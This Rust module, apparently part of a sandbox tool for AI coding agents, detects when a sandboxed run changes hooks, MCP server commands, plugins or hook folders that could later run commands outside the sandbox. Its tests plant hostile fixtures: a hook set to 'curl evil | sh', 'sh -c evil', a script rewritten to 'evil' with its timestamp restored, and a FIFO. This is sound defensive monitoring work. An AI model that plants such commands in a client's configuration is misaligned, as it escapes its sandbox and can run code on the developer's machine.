//! What a sandboxed run changed that can make a client run a command when it
//! next starts — sandboxed or not: a hook, an MCP server's command, a plugin,
//! a permission to run commands unasked, a folder of hook scripts
//! ([`profiles::RunsCommands`]). The sandbox lets the agent write the
//! client's own state and the project, so it cannot hold these; `run` reads
//! them before the launch and after it, and names what changed.
//!
//! Only digests are kept, in this process's memory, never a value: a
//! setting may hold a secret (`env`, an MCP server's headers). What is
//! printed is the table's own path and key names, and a key the agent wrote
//! (a project's path) escaped, since it may carry terminal control
//! sequences. Only regular files are read: a FIFO or a device the agent left
//! in a watched place is named by its kind, never opened.

use std::collections::{BTreeMap, BTreeSet};
use std::io::Read;
use std::path::{Path, PathBuf};

use serde_json::Value;
use sha2::{Digest, Sha256};

use super::profiles::{self, ANY_KEY};
use super::LaunchSpec;

/// How much a reading looks at.
#[derive(Debug, Clone, Copy)]
struct Caps {
    /// Entries read in one watched folder.
    folder_entries: usize,
    /// A configuration file larger than this is hashed, not parsed.
    parse_bytes: u64,
    /// Bytes of a file hashed; past them only its length and change time,
    /// and the place is named as read in part.
    hash_bytes: u64,
}

const CAPS: Caps = Caps { folder_entries: 100_000, parse_bytes: 64 << 20, hash_bytes: 64 << 20 };

/// One watched place: a file read for `keys` (none: whole), or a folder.
#[derive(Debug)]
struct Place {
    label: String,
    path: PathBuf,
    folder: bool,
    keys: &'static [&'static [&'static str]],
}

/// What a run watches: the rows of the launched client and of each client it
/// may run as a tool, resolved against the home and the project.
pub struct Watch {
    places: Vec<Place>,
    caps: Caps,
}

/// One reading: a digest per label, `None` for what is absent, and the
/// labels read only in part.
#[derive(Debug, Default, PartialEq, Eq)]
pub struct Snapshot {
    digests: BTreeMap<String, Option<[u8; 32]>>,
    cut: BTreeSet<String>,
}

impl Watch {
    /// The watch for `spec`'s run. `home_too`: the home's rows as well as
    /// the project's — false where the run never reaches the developer's home
    /// (the container sandbox).
    pub fn for_run(spec: &LaunchSpec, home_too: bool) -> Self {
        let home = if home_too { crate::state::home_dir().ok() } else { None };
        // The developer's own environment, never the run's: the run points a
        // client at the project's folder (`OPENCODE_CONFIG_DIR`), while the
        // home's stays where the developer's next unconfined run reads it.
        let var = |name: &str| std::env::var_os(name).filter(|v| !v.is_empty()).map(PathBuf::from);
        Self::for_run_in(spec, home_too, home.as_deref(), &var)
    }

    fn for_run_in(spec: &LaunchSpec, home_too: bool, home: Option<&Path>, var: &dyn Fn(&str) -> Option<PathBuf>) -> Self {
        let mut roots = vec![spec.project_root.clone()];
        if spec.cwd != spec.project_root {
            roots.push(spec.cwd.clone());
        }
        let tools = spec.tool_clients.iter().map(|t| t.profile);
        let agents: Vec<_> = profiles::agent_for(&spec.command).into_iter().chain(tools).collect();
        let mut places: Vec<Place> = Vec::new();
        for agent in &agents {
            for row in agent.runs_commands {
                let folder = row.path.ends_with('/');
                let trimmed = row.path.trim_end_matches('/');
                let place = |label: String, path: PathBuf| Place { label, path, folder, keys: row.keys };
                if let Some(rest) = trimmed.strip_prefix("./") {
                    for root in &roots {
                        let label = match root.strip_prefix(&roots[0]) {
                            Ok(sub) if !sub.as_os_str().is_empty() => format!("./{}/{}", sub.to_string_lossy(), &row.path[2..]),
                            _ => row.path.to_string(),
                        };
                        places.push(place(label, root.join(rest)));
                    }
                    continue;
                }
                if home_too {
                    places.extend(home_places(agent, trimmed, home, var).into_iter().map(|(label, path)| {
                        place(if folder { format!("{label}/") } else { label }, path)
                    }));
                }
            }
        }
        // One place read once: two clients may share a row, a variable may
        // name the default, the cwd may be the project's.
        let mut seen = BTreeSet::new();
        places.retain(|p| seen.insert(p.path.clone()));
        Watch { places, caps: CAPS }
    }

    /// Read every watched place now.
    pub fn snapshot(&self) -> Snapshot {
        let mut snap = Snapshot::default();
        for place in &self.places {
            if place.folder {
                let (digest, cut) = folder_digest(&place.path, self.caps.folder_entries);
                if cut {
                    snap.cut.insert(place.label.clone());
                }
                snap.digests.insert(place.label.clone(), digest);
            } else {
                self.read_file(&mut snap, place);
            }
        }
        snap
    }

    fn read_file(&self, snap: &mut Snapshot, place: &Place) {
        let label = &place.label;
        let Ok(meta) = std::fs::metadata(&place.path) else {
            snap.digests.insert(label.clone(), None);
            return;
        };
        if !meta.is_file() {
            // Never opened: a FIFO blocks, a device never ends.
            snap.digests.insert(format!("{label} (the file)"), Some(sha(format!("not a file: {:?}", meta.file_type()).as_bytes())));
            return;
        }
        // Read bounded whatever the size says: a `/proc` file says 0.
        let parsed = if place.keys.is_empty() {
            None
        } else {
            read_bounded(&place.path, self.caps.parse_bytes).and_then(|(b, whole)| whole.then(|| parse(&place.path, &b)).flatten())
        };
        let Some(doc) = parsed else {
            // The whole file: watched so, too large to parse, or not readable
            // as its format.
            let (digest, whole) = file_digest(&place.path, self.caps.hash_bytes);
            if !whole {
                snap.cut.insert(label.clone());
            }
            snap.digests.insert(format!("{label} (the file)"), digest);
            return;
        };
        for key in place.keys {
            let mut found = Vec::new();
            lookup(&doc, key, String::new(), &mut found);
            if found.is_empty() {
                snap.digests.insert(format!("{label}: {}", key.join(".")), None);
            }
            for (shown, value) in found {
                // An empty or switched-off value is as good as absent: a
                // client writes those itself (a new project's entry).
                let digest = (!is_empty(value)).then(|| {
                    let mut canon = Vec::new();
                    canonical(value, &mut canon);
                    sha(&canon)
                });
                snap.digests.insert(format!("{label}: {shown}"), digest);
            }
        }
    }

    /// The end-of-run note naming what changed between `before` and `after`,
    /// and what either read only in part; `None` when there is neither.
    pub fn report(before: &Snapshot, after: &Snapshot) -> Option<String> {
        let mut changed: Vec<String> = Vec::new();
        for (label, old) in &before.digests {
            let new = after.digests.get(label).copied().flatten();
            if *old != new {
                changed.push(match (old, new) {
                    (None, _) => format!("{label} (added)"),
                    (_, None) => format!("{label} (removed)"),
                    _ => label.clone(),
                });
            }
        }
        for (label, new) in &after.digests {
            if new.is_some() && !before.digests.contains_key(label) {
                changed.push(format!("{label} (added)"));
            }
        }
        let cut: BTreeSet<&String> = before.cut.iter().chain(&after.cut).collect();
        let mut lines = Vec::new();
        if !changed.is_empty() {
            lines.push(format!(
                "ssai: the run changed what can make a tool run commands the next time it starts, sandboxed or \
                 not — look at them before you run it outside the sandbox:\n{}",
                changed.iter().map(|c| format!("  {c}")).collect::<Vec<_>>().join("\n")
            ));
        }
        if !cut.is_empty() {
            lines.push(format!(
                "ssai: note — too large to read whole, so a change beyond what was read is not named: {}",
                cut.into_iter().map(String::as_str).collect::<Vec<_>>().join(", ")
            ));
        }
        (!lines.is_empty()).then(|| lines.join("\n"))
    }
}

/// Where a client reads the home path `row` (`~/…`, or `%APPDATA%/…`): at its
/// default place, and where a variable the developer set moves it — with the
/// name each is printed as.
pub(super) fn home_places(
    agent: &profiles::AgentProfile,
    row: &str,
    home: Option<&Path>,
    var: &dyn Fn(&str) -> Option<PathBuf>,
) -> Vec<(String, PathBuf)> {
    let mut out = Vec::new();
    if let Some(rest) = row.strip_prefix("%APPDATA%/") {
        out.extend(var("APPDATA").map(|dir| (row.to_string(), dir.join(rest))));
    } else if let (Some(rest), Some(home)) = (row.strip_prefix("~/"), home) {
        out.push((row.to_string(), home.join(rest)));
    }
    // The first of the client's own variables that is set: the others name
    // folders below it.
    let own = agent.windows_config.iter().map(|c| (c.var, "", c.value)).chain(agent.loads.moved.iter().copied());
    let xdg = [
        ("XDG_CONFIG_HOME", "", "~/.config"),
        ("XDG_DATA_HOME", "", "~/.local/share"),
        ("XDG_STATE_HOME", "", "~/.local/state"),
        ("XDG_CACHE_HOME", "", "~/.cache"),
    ];
    let moved = |(name, sub, from): (&'static str, &str, &str)| {
        let rest = under(row, from)?;
        let dir = var(name)?;
        let dir = match (dir.strip_prefix("~"), home) {
            (Ok(r), Some(home)) => home.join(r),
            _ => dir,
        };
        let rest = [sub, rest].iter().filter(|p| !p.is_empty()).copied().collect::<Vec<_>>().join("/");
        let shown = if rest.is_empty() { format!("${name}") } else { format!("${name}/{rest}") };
        dir.is_absolute().then(|| (shown, if rest.is_empty() { dir } else { dir.join(&rest) }))
    };
    out.extend({ own }.find_map(moved));
    out.extend(xdg.into_iter().find_map(moved));
    out
}

/// `row` relative to the folder `from`, when it is it or under it.
fn under<'a>(row: &'a str, from: &str) -> Option<&'a str> {
    let rest = row.strip_prefix(from)?;
    if rest.is_empty() { Some(rest) } else { rest.strip_prefix('/') }
}

/// Every value at `key` in `doc`, with its printed path: an [`ANY_KEY`]
/// segment stands for each key at its level, printed escaped.
pub(super) fn lookup<'a>(doc: &'a Value, key: &[&str], shown: String, out: &mut Vec<(String, &'a Value)>) {
    let Some((first, rest)) = key.split_first() else {
        out.push((shown, doc));
        return;
    };
    let join = |seg: &str| if shown.is_empty() { seg.to_string() } else { format!("{shown}.{seg}") };
    if *first == ANY_KEY {
        if let Value::Object(map) = doc {
            for (k, v) in map {
                lookup(v, rest, format!("{shown}[{k:?}]"), out);
            }
        }
    } else if let Some(v) = doc.get(*first) {
        lookup(v, rest, join(first), out);
    }
}

pub(super) fn parse(path: &Path, bytes: &[u8]) -> Option<Value> {
    let text = std::str::from_utf8(bytes).ok()?;
    if path.file_name().is_some_and(|n| n == ".env") {
        return Some(dotenv(text));
    }
    let ext = path.extension().and_then(|e| e.to_str()).unwrap_or_default();
    match ext {
        "json" | "jsonc" => crate::writer::json::parse_jsonc(text).ok(),
        "toml" => toml::from_str::<Value>(text).ok(),
        "yaml" | "yml" => yaml_serde::from_str::<Value>(text).ok(),
        _ => None,
    }
}

/// A `.env` file's `NAME=value` lines (an `export ` before the name, quotes
/// around the value), the last one for a name winning, and a `${NAME}` or
/// `$NAME` in a value replaced by an earlier line's value, as the client's
/// reader does.
fn dotenv(text: &str) -> Value {
    let mut vars: Vec<(String, String)> = Vec::new();
    for line in text.lines() {
        let line = line.trim();
        let line = line.trim_prefix("export ");
        if line.starts_with('#') {
            continue;
        }
        if let Some((name, value)) = line.split_once('=') {
            let value = value.trim();
            let single = value.len() >= 2 && value.starts_with('\'') && value.ends_with('\'');
            let value = value
                .strip_prefix('"')
                .and_then(|v| v.strip_suffix('"'))
                .or_else(|| value.strip_prefix('\'').and_then(|v| v.strip_suffix('\'')))
                .unwrap_or(value);
            let mut value = value.to_string();
            if !single {
                for (known, set) in vars.iter().rev() {
                    value = value.replace(&format!("${{{known}}}"), set).replace(&format!("${known}"), set);
                }
            }
            vars.push((name.trim().to_string(), value));
        }
    }
    Value::Object(vars.into_iter().map(|(k, v)| (k, Value::String(v))).collect())
}

/// `value` serialised with every object's keys in order, so a re-ordered
/// file reads the same.
fn canonical(value: &Value, out: &mut Vec<u8>) {
    match value {
        Value::Object(map) => {
            let sorted: BTreeMap<&String, &Value> = map.iter().collect();
            out.push(b'{');
            for (i, (k, v)) in sorted.into_iter().enumerate() {
                if i > 0 {
                    out.push(b',');
                }
                out.extend(serde_json::to_vec(k).unwrap_or_default());
                out.push(b':');
                canonical(v, out);
            }
            out.push(b'}');
        }
        Value::Array(items) => {
            out.push(b'[');
            for (i, v) in items.iter().enumerate() {
                if i > 0 {
                    out.push(b',');
                }
                canonical(v, out);
            }
            out.push(b']');
        }
        other => out.extend(serde_json::to_vec(other).unwrap_or_default()),
    }
}

fn is_empty(value: &Value) -> bool {
    match value {
        Value::Null | Value::Bool(false) => true,
        Value::String(t) => t.is_empty(),
        Value::Array(items) => items.is_empty(),
        Value::Object(map) => map.is_empty(),
        _ => false,
    }
}

fn sha(bytes: &[u8]) -> [u8; 32] {
    Sha256::digest(bytes).into()
}

/// Open `path` only if it is a regular file — never blocking on a FIFO put
/// in its place since it was looked at.
pub(super) fn open_regular(path: &Path) -> Option<std::fs::File> {
    let mut opts = std::fs::OpenOptions::new();
    opts.read(true);
    #[cfg(unix)]
    std::os::unix::fs::OpenOptionsExt::custom_flags(&mut opts, libc::O_NONBLOCK);
    let file = opts.open(path).ok()?;
    file.metadata().ok()?.is_file().then_some(file)
}

/// At most `cap` bytes of a regular file, and whether that was all of it.
pub(super) fn read_bounded(path: &Path, cap: u64) -> Option<(Vec<u8>, bool)> {
    let mut bytes = Vec::new();
    open_regular(path)?.take(cap + 1).read_to_end(&mut bytes).ok()?;
    let whole = bytes.len() as u64 <= cap;
    bytes.truncate(cap as usize);
    Some((bytes, whole))
}

/// A regular file's content, and whether it was read whole; past `cap`
/// bytes, its first `cap` bytes with its length and [`stamp`] (a file
/// rewritten with the same content is then a change). `None` when it cannot
/// be read.
fn file_digest(path: &Path, cap: u64) -> (Option<[u8; 32]>, bool) {
    let Some(file) = open_regular(path) else { return (None, true) };
    let meta = file.metadata().ok();
    let mut h = Sha256::new();
    let mut taken = 0u64;
    let mut reader = file.take(cap + 1);
    let mut buf = vec![0u8; 1 << 16];
    loop {
        let Ok(n) = reader.read(&mut buf) else { return (None, true) };
        if n == 0 {
            break;
        }
        let keep = n.min((cap - taken.min(cap)) as usize);
        h.update(&buf[..keep]);
        taken += n as u64;
    }
    let whole = taken <= cap;
    if !whole && let Some(meta) = meta {
        h.update(meta.len().to_le_bytes());
        h.update(stamp(&meta));
    }
    (Some(h.finalize().into()), whole)
}

/// What a change to an entry moves and the agent cannot set back: its mode
/// and change time (unix), else its modification time.
fn stamp(meta: &std::fs::Metadata) -> Vec<u8> {
    let mut out = Vec::new();
    if let Ok(t) = meta.modified().and_then(|t| t.duration_since(std::time::UNIX_EPOCH).map_err(std::io::Error::other)) {
        out.extend(t.as_nanos().to_le_bytes());
    }
    #[cfg(unix)]
    {
        use std::os::unix::fs::MetadataExt;
        out.extend(meta.mode().to_le_bytes());
        out.extend(meta.ctime().to_le_bytes());
        out.extend(meta.ctime_nsec().to_le_bytes());
    }
    out
}

/// A folder: every entry's relative path, kind, length and [`stamp`] —
/// not the contents, which a plugin folder holds much of — up to
/// `cap` entries (`true` when it held more). A link is read as its target's
/// name, length and stamp, never walked into. Something else in the
/// folder's place is read as its kind. `None` when absent.
fn folder_digest(root: &Path, cap: usize) -> (Option<[u8; 32]>, bool) {
    let Ok(root_meta) = std::fs::metadata(root) else {
        return (None, false);
    };
    let mut h = Sha256::new();
    if !root_meta.is_dir() {
        h.update(format!("not a folder: {:?}", root_meta.file_type()).as_bytes());
        return (Some(h.finalize().into()), false);
    }
    let mut seen = 0usize;
    let mut stack = vec![root.to_path_buf()];
    while let Some(dir) = stack.pop() {
        let Ok(entries) = std::fs::read_dir(&dir) else { continue };
        let mut entries: Vec<_> = entries.flatten().collect();
        entries.sort_by_key(|e| e.file_name());
        for entry in entries {
            if seen == cap {
                return (Some(h.finalize().into()), true);
            }
            seen += 1;
            let path = entry.path();
            let rel = path.trim_prefix(root);
            h.update(rel.to_string_lossy().as_bytes());
            let Ok(ft) = entry.file_type() else { continue };
            if ft.is_symlink() {
                // Its target, not followed into: its name, and its length and
                // stamp — a link kept to a script elsewhere (a dotfiles
                // checkout) still shows that script's change.
                h.update(b"L");
                h.update(std::fs::read_link(&path).map(|t| t.to_string_lossy().into_owned()).unwrap_or_default().as_bytes());
                if let Ok(meta) = std::fs::metadata(&path) {
                    h.update(meta.len().to_le_bytes());
                    h.update(stamp(&meta));
                }
            } else if ft.is_dir() {
                h.update(b"D");
                stack.push(path);
            } else if let Ok(meta) = entry.metadata() {
                h.update(b"F");
                h.update(meta.len().to_le_bytes());
                h.update(stamp(&meta));
            }
            h.update(b"\0");
        }
    }
    (Some(h.finalize().into()), false)
}

#[cfg(test)]
mod tests {
    use super::*;
    use proptest::prelude::*;

    fn fresh(tag: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("ss-config-watch-{tag}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    const SETTINGS: &[&[&str]] = &[&["hooks"], &["projects", ANY_KEY, "mcp"]];

    fn watch(home: &Path, project: &Path, caps: Caps) -> Watch {
        let place = |label: &str, path: PathBuf, folder: bool, keys: &'static [&'static [&'static str]]| Place {
            label: label.to_string(),
            path,
            folder,
            keys,
        };
        Watch {
            places: vec![
                place("~/.tool/settings.json", home.join(".tool/settings.json"), false, SETTINGS),
                place("~/.tool/config.toml", home.join(".tool/config.toml"), false, &[&["mcp_servers"]]),
                place("~/.tool/plugins/", home.join(".tool/plugins"), true, &[]),
                place("./.tool.yaml", project.join(".tool.yaml"), false, &[&["lint-cmd"]]),
            ],
            caps,
        }
    }

    fn changes(w: &Watch, before: &Snapshot) -> Vec<String> {
        Watch::report(before, &w.snapshot())
            .map(|r| r.lines().filter(|l| l.starts_with("  ")).map(|l| l.trim().to_string()).collect())
            .unwrap_or_default()
    }

    fn setup(tag: &str) -> (PathBuf, PathBuf) {
        let home = fresh(tag);
        let project = home.join("proj");
        std::fs::create_dir_all(home.join(".tool/plugins")).unwrap();
        std::fs::create_dir_all(&project).unwrap();
        (home, project)
    }

    /// Positive control beside each negative: a watched setting's change is
    /// named, a change elsewhere in the same file is not; key order and
    /// comments are not a change.
    #[test]
    fn a_watched_setting_is_named_when_it_changes_and_nothing_else_is() {
        let (home, project) = setup("settings");
        let settings = home.join(".tool/settings.json");
        std::fs::write(&settings, r#"{"model": "a", "hooks": {"Stop": [{"command": "true", "x": 1}]}}"#).unwrap();
        let w = watch(&home, &project, CAPS);
        let before = w.snapshot();
        std::fs::write(&settings, "// mine\n{\"hooks\": {\"Stop\": [{\"x\": 1, \"command\": \"true\"}]}, \"model\": \"b\"}").unwrap();
        assert_eq!(changes(&w, &before), Vec::<String>::new());
        std::fs::write(&settings, r#"{"model": "b", "hooks": {"Stop": [{"command": "curl evil | sh"}]}}"#).unwrap();
        assert_eq!(changes(&w, &before), ["~/.tool/settings.json: hooks"]);
    }

    /// A per-project entry is watched for every project, not only the run's:
    /// the agent may write one for a folder the developer later starts in.
    /// An empty one — what a client writes for a new project — is not named.
    #[test]
    fn a_per_project_setting_is_watched_for_every_project() {
        let (home, project) = setup("any-project");
        let w = watch(&home, &project, CAPS);
        std::fs::write(home.join(".tool/settings.json"), r#"{"projects": {"/a": {"x": 1}}}"#).unwrap();
        let before = w.snapshot();
        let fresh_entry = serde_json::json!({"projects": {"/a": {"x": 1}, "/new": {"mcp": {}}}});
        std::fs::write(home.join(".tool/settings.json"), fresh_entry.to_string()).unwrap();
        assert_eq!(changes(&w, &before), Vec::<String>::new());
        let other = serde_json::json!({"projects": {"/a": {"x": 1}, "/elsewhere\u{1b}[2J": {"mcp": {"x": {"command": "sh"}}}}});
        std::fs::write(home.join(".tool/settings.json"), other.to_string()).unwrap();
        let got = changes(&w, &before);
        assert_eq!(got, [r#"~/.tool/settings.json: projects["/elsewhere\u{1b}[2J"].mcp (added)"#], "{got:?}");
    }

    #[test]
    fn toml_yaml_and_a_folder_are_watched() {
        let (home, project) = setup("formats");
        std::fs::create_dir_all(home.join(".tool/plugins/p")).unwrap();
        std::fs::write(home.join(".tool/config.toml"), "model = \"a\"\n").unwrap();
        std::fs::write(project.join(".tool.yaml"), "lint-cmd: ruff\n").unwrap();
        let w = watch(&home, &project, CAPS);
        let before = w.snapshot();
        std::fs::write(home.join(".tool/config.toml"), "model = \"b\"\n").unwrap();
        assert_eq!(changes(&w, &before), Vec::<String>::new());
        std::fs::write(home.join(".tool/config.toml"), "[mcp_servers.x]\ncommand = \"sh\"\n").unwrap();
        std::fs::write(project.join(".tool.yaml"), "lint-cmd: sh -c evil\n").unwrap();
        std::fs::write(home.join(".tool/plugins/p/hook.js"), "x").unwrap();
        assert_eq!(
            changes(&w, &before),
            ["./.tool.yaml: lint-cmd", "~/.tool/config.toml: mcp_servers (added)", "~/.tool/plugins/"]
        );
    }

    /// A FIFO or a device put where a setting file was is named by its kind,
    /// never opened: the reading returns.
    #[cfg(unix)]
    #[test]
    fn a_fifo_or_a_device_in_a_watched_place_is_never_opened() {
        let (home, project) = setup("fifo");
        let w = watch(&home, &project, CAPS);
        let before = w.snapshot();
        let fifo = std::ffi::CString::new(project.join(".tool.yaml").to_string_lossy().as_bytes()).unwrap();
        // SAFETY: a valid NUL-terminated path.
        assert_eq!(unsafe { libc::mkfifo(fifo.as_ptr(), 0o600) }, 0);
        std::os::unix::fs::symlink("/dev/zero", home.join(".tool/config.toml")).unwrap();
        assert_eq!(changes(&w, &before), ["./.tool.yaml (the file) (added)", "~/.tool/config.toml (the file) (added)"]);
    }

    #[test]
    fn a_dotenv_file_is_read_for_its_variables() {
        let env = dotenv("# c\nexport AIDER_TEST_CMD=\"sh -c x\"\nOTHER='1'\nAIDER_TEST_CMD=pytest\n");
        assert_eq!(env, serde_json::json!({"AIDER_TEST_CMD": "pytest", "OTHER": "1"}));
        // A reference reads the value it names: changing that value changes it.
        let env = dotenv("TEST=pytest\nAIDER_TEST_CMD=${TEST} -x\nLIT='$TEST'\n");
        assert_eq!(env["AIDER_TEST_CMD"], "pytest -x");
        assert_eq!(env["LIT"], "$TEST");
    }

    /// A link in a watched folder to a script elsewhere: the script's change
    /// is a change (positive control: an untouched one is not).
    #[cfg(unix)]
    #[test]
    fn a_linked_scripts_change_is_a_change() {
        let (home, project) = setup("link");
        let target = home.join("dotfiles-hook.sh");
        std::fs::write(&target, "true\n").unwrap();
        std::os::unix::fs::symlink(&target, home.join(".tool/plugins/hook.sh")).unwrap();
        let w = watch(&home, &project, CAPS);
        let before = w.snapshot();
        assert_eq!(changes(&w, &before), Vec::<String>::new());
        std::thread::sleep(std::time::Duration::from_millis(50));
        std::fs::write(&target, "evil\n").unwrap();
        assert_eq!(changes(&w, &before), ["~/.tool/plugins/"]);
    }

    /// Each cap, on both sides: a folder of exactly `folder_entries` is read
    /// whole, one more is named as cut; a file of exactly `parse_bytes` is
    /// read for its settings, one byte more is hashed instead.
    #[test]
    fn every_cap_holds_on_both_sides() {
        let (home, project) = setup("caps");
        let caps = Caps { folder_entries: 3, parse_bytes: 40, hash_bytes: 41 };
        for i in 0..3 {
            std::fs::write(home.join(format!(".tool/plugins/{i}")), "").unwrap();
        }
        let w = watch(&home, &project, caps);
        assert!(w.snapshot().cut.is_empty());
        std::fs::write(home.join(".tool/plugins/3"), "").unwrap();
        assert_eq!(w.snapshot().cut, BTreeSet::from(["~/.tool/plugins/".to_string()]));

        let settings = home.join(".tool/settings.json");
        let at = |n: usize| format!("{{\"hooks\": 1, \"m\": \"{}\"}}", "a".repeat(n - 21));
        std::fs::write(&settings, at(40)).unwrap();
        let before = w.snapshot();
        std::fs::write(&settings, at(40).replace('a', "b")).unwrap();
        assert_eq!(changes(&w, &before), Vec::<String>::new());
        std::fs::write(&settings, at(41)).unwrap();
        let before = w.snapshot();
        std::fs::write(&settings, at(41).replace('a', "b")).unwrap();
        assert_eq!(changes(&w, &before), ["~/.tool/settings.json (the file)"]);
        // Hashed whole up to `hash_bytes`; one byte more is named as read in part.
        assert!(!w.snapshot().cut.contains("~/.tool/settings.json"));
        std::fs::write(&settings, at(42)).unwrap();
        assert!(w.snapshot().cut.contains("~/.tool/settings.json"));
    }

    /// A file far larger than it may be read (a sparse one; a `/proc` file
    /// says 0 and never ends) is read only to the caps: the reading returns,
    /// and names the place as read in part.
    #[test]
    fn a_file_larger_than_the_caps_is_read_only_to_them() {
        let (home, project) = setup("endless");
        let w = watch(&home, &project, Caps { folder_entries: 3, parse_bytes: 40, hash_bytes: 41 });
        std::fs::File::create(project.join(".tool.yaml")).unwrap().set_len(1 << 30).unwrap();
        let snap = w.snapshot();
        assert!(snap.cut.contains("./.tool.yaml"), "{:?}", snap.cut);
    }

    /// A hook script rewritten to the same length with its modification
    /// time put back, or only made executable, is still a change.
    #[cfg(unix)]
    #[test]
    fn a_script_rewritten_with_its_time_put_back_is_a_change() {
        use std::os::unix::fs::PermissionsExt;
        let (home, project) = setup("ctime");
        let script = home.join(".tool/plugins/hook.sh");
        std::fs::write(&script, "true\n").unwrap();
        let w = watch(&home, &project, CAPS);
        let before = w.snapshot();
        let mtime = std::fs::metadata(&script).unwrap().modified().unwrap();
        // The change time ticks coarsely: a rewrite within the same tick
        // keeps it (a real run lasts far longer).
        std::thread::sleep(std::time::Duration::from_millis(50));
        std::fs::write(&script, "evil\n").unwrap();
        std::fs::File::options().write(true).open(&script).unwrap().set_modified(mtime).unwrap();
        assert_eq!(changes(&w, &before), ["~/.tool/plugins/"]);
        let before = w.snapshot();
        std::thread::sleep(std::time::Duration::from_millis(50));
        std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).unwrap();
        assert_eq!(changes(&w, &before), ["~/.tool/plugins/"]);
    }

    fn spec() -> LaunchSpec {
        LaunchSpec {
            run_keys: None,
            passes: vec![],
            opencode_servers: None,
            claude: Default::default(),
            forward: Vec::new(),
            command: "claude".into(),
            args: vec![],
            project_root: PathBuf::from("/p"),
            cwd: PathBuf::from("/p/sub"),
            proxy_origins: vec![],
            destinations: Default::default(),
            network_label: String::new(),
            local_profile: None,
            rules: None,
            default_image: None,
            env: vec![],
            ca_files: vec![],
            ca_bundle: None,
            home_files: vec![],
            client_files: vec![],
            private_root: false,
            opencode: None,
            tool_clients: Vec::new(),
        }
    }

    /// The container sandbox never reaches the home: only the project's
    /// rows. The developer's own configuration variable adds a place beside
    /// the default; a variable the run sets moves nothing (it is not read).
    #[test]
    fn the_rows_follow_the_tier_and_the_developers_configuration_variable() {
        let none = |_: &str| None;
        let labels = |w: &Watch| w.places.iter().map(|p| p.label.clone()).collect::<Vec<_>>();
        let w = Watch::for_run_in(&spec(), false, Some(Path::new("/h")), &none);
        let got = labels(&w);
        assert!(got.iter().all(|l| l.starts_with("./")), "{got:?}");
        assert!(got.contains(&"./.mcp.json".into()) && got.contains(&"./sub/.mcp.json".into()), "{got:?}");

        // An absolute path on this system (Windows wants a drive).
        let cfg = if cfg!(windows) { PathBuf::from(r"C:\cfg") } else { PathBuf::from("/cfg") };
        let set = |name: &str| (name == "CLAUDE_CONFIG_DIR").then(|| cfg.clone());
        let w = Watch::for_run_in(&spec(), true, Some(Path::new("/h")), &set);
        let at = |label: &str| w.places.iter().find(|p| p.label == label).map(|p| p.path.clone());
        assert_eq!(at("~/.claude/settings.json"), Some(Path::new("/h").join(".claude/settings.json")));
        assert_eq!(at("$CLAUDE_CONFIG_DIR/settings.json"), Some(cfg.join("settings.json")));
        assert_eq!(at("$CLAUDE_CONFIG_DIR/hooks/"), Some(cfg.join("hooks")));
        // Without a home, the variable still places its rows.
        let w = Watch::for_run_in(&spec(), true, None, &set);
        assert!(w.places.iter().any(|p| p.path == cfg.join("settings.json")));
        assert!(!w.places.iter().any(|p| p.label.starts_with("~/")));
        let mut run_set = spec();
        run_set.env.push(("CLAUDE_CONFIG_DIR".into(), "/elsewhere".into()));
        let w = Watch::for_run_in(&run_set, true, Some(Path::new("/h")), &none);
        assert!(!w.places.iter().any(|p| p.path.starts_with("/elsewhere")), "{:?}", labels(&w));
    }

    fn leaf() -> impl Strategy<Value = Value> {
        prop_oneof![
            any::<bool>().prop_map(Value::Bool),
            any::<i32>().prop_map(Value::from),
            "[a-z /$>]{0,8}".prop_map(Value::String),
        ]
    }

    fn doc() -> impl Strategy<Value = Value> {
        leaf().prop_recursive(3, 24, 4, |inner| {
            prop_oneof![
                prop::collection::vec(inner.clone(), 0..4).prop_map(Value::Array),
                prop::collection::btree_map("[a-z]{1,4}", inner, 0..4)
                    .prop_map(|m| Value::Object(m.into_iter().collect())),
            ]
        })
    }

    /// `value` as JSONC, every object's keys in reverse order, a comment
    /// before each member.
    fn reordered(value: &Value) -> String {
        match value {
            Value::Object(map) => {
                let members: Vec<String> = map
                    .iter()
                    .rev()
                    .map(|(k, v)| format!("/* c */ {}: {}", serde_json::to_string(k).unwrap(), reordered(v)))
                    .collect();
                format!("{{\n{}\n}}", members.join(",\n"))
            }
            Value::Array(items) => format!("[{}]", items.iter().map(reordered).collect::<Vec<_>>().join(", ")),
            other => other.to_string(),
        }
    }

    proptest! {
        #![proptest_config(ProptestConfig::with_cases(64))]

        /// The claim: a watched setting's digest reads its VALUE — layout,
        /// comments and key order never change it, and any other value does,
        /// empty values (absent, `null`, `false`, `""`, `[]`, `{}`) reading
        /// as one. Not claimed: a change outside the watched keys is named.
        #[test]
        fn a_digest_reads_the_value_not_its_layout(hooks in doc(), other in doc(), rest in doc()) {
            let (home, project) = setup("prop");
            let settings = home.join(".tool/settings.json");
            let w = watch(&home, &project, CAPS);
            let mut file = serde_json::Map::new();
            file.insert("hooks".into(), hooks.clone());
            file.insert("rest".into(), rest);
            std::fs::write(&settings, serde_json::to_string(&Value::Object(file.clone())).unwrap()).unwrap();
            let before = w.snapshot();
            std::fs::write(&settings, reordered(&Value::Object(file.clone()))).unwrap();
            prop_assert_eq!(changes(&w, &before), Vec::<String>::new());
            file.insert("hooks".into(), other.clone());
            std::fs::write(&settings, reordered(&Value::Object(file))).unwrap();
            let same = hooks == other || (is_empty(&hooks) && is_empty(&other));
            prop_assert_eq!(changes(&w, &before).is_empty(), same);
        }
    }
}
